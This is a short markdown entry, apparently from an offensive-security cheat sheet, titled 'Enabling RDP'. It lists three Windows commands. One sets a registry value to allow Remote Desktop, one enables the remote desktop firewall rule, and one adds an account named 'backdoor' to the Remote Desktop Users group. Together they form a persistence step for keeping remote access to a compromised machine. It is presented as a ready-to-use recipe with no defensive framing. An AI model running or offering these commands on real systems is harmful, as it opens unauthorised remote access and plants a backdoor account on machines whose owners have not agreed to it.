---
name: "Enabling RDP"
url: ""
tagline: "Windows RDP enable command"
order: 6
added: 2022-09-28
---

```shell
reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="remote desktop" new enable=Yes
net localgroup "Remote Desktop Users" "backdoor" /add
```
